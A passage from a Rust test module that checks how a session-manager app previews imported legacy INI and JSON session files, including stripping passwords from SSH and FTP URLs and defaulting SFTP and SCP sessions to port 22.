            .any(|warning| warning.contains("Desktop/XDMCP 已跳过")));
        assert!(!preview
            .warnings
            .iter()
            .any(|warning| warning.contains("当前仅导入 SSH 会话")));
    }

    #[test]
    fn previews_legacy_ini_urls_strip_userinfo_passwords() {
        let text = "Production/SSH=ssh://deploy:super-secret@api.example.com:2222\n\
                    Production/FTP=ftp://files:ftp-secret@files.example.com";

        let preview = preview_legacy_ini_import(text, vec![]).expect("preview");
        let serialized = serde_json::to_string(&preview).expect("serialize");

        assert_eq!(preview.sessions.len(), 2);
        assert_eq!(preview.sessions[0].protocol, "ssh");
        assert_eq!(preview.sessions[0].username, Some("deploy".to_string()));
        assert_eq!(preview.sessions[0].host, "api.example.com");
        assert_eq!(preview.sessions[0].port, 2222);
        assert_eq!(preview.sessions[1].protocol, "ftp");
        assert_eq!(preview.sessions[1].username, Some("files".to_string()));
        assert_eq!(preview.sessions[1].host, "files.example.com");
        assert_eq!(preview.ignored_secret_field_count, 2);
        assert!(preview
            .warnings
            .iter()
            .any(|warning| warning.contains("URL 用户信息包含密码，已忽略")));
        assert!(!serialized.contains("super-secret"));
        assert!(!serialized.contains("ftp-secret"));
    }

    #[test]
    fn previews_legacy_ini_supports_sftp_and_scp_with_ssh_port_defaults() {
        let text = "Production/SFTP=sftp://deploy@sftp.example.com\n\
                    Production/SCP=scp://deploy@scp.example.com";

        let preview = preview_legacy_ini_import(text, vec![]).expect("preview");

        assert_eq!(preview.sessions.len(), 2);
        assert_eq!(preview.sessions[0].protocol, "sftp");
        assert_eq!(preview.sessions[0].port, 22);
        assert_eq!(preview.sessions[1].protocol, "scp");
        assert_eq!(preview.sessions[1].port, 22);
        assert!(preview.warnings.is_empty());
    }

    #[test]
    fn previews_stacio_json_supports_sftp_and_scp_sessions() {
        let json = r#"{
            "format": "stacio.sessions.v1",
            "folders": [],
            "sessions": [
                {
                    "id": "sftp_session",
                    "folder_id": null,
                    "name": "SFTP",
                    "protocol": "sftp",
                    "host": "sftp.example.com",
                    "port": 22,
                    "username": "deploy",
                    "private_key_path": null,
                    "credential_id": null,
                    "tags": [],
                    "last_opened_at": null
                },
                {
                    "id": "scp_session",
                    "folder_id": null,
                    "name": "SCP",
                    "protocol": "scp",
                    "host": "scp.example.com",
                    "port": 22,
                    "username": "deploy",
                    "private_key_path": null,
                    "credential_id": null,
                    "tags": [],
                    "last_opened_at": null
                }
            ]
        }"#;

        let preview = preview_stacio_json_import(json, vec![]).expect("preview json");

        assert_eq!(preview.sessions.len(), 2);
        assert_eq!(preview.sessions[0].protocol, "sftp");
        assert_eq!(preview.sessions[1].protocol, "scp");
    }
}
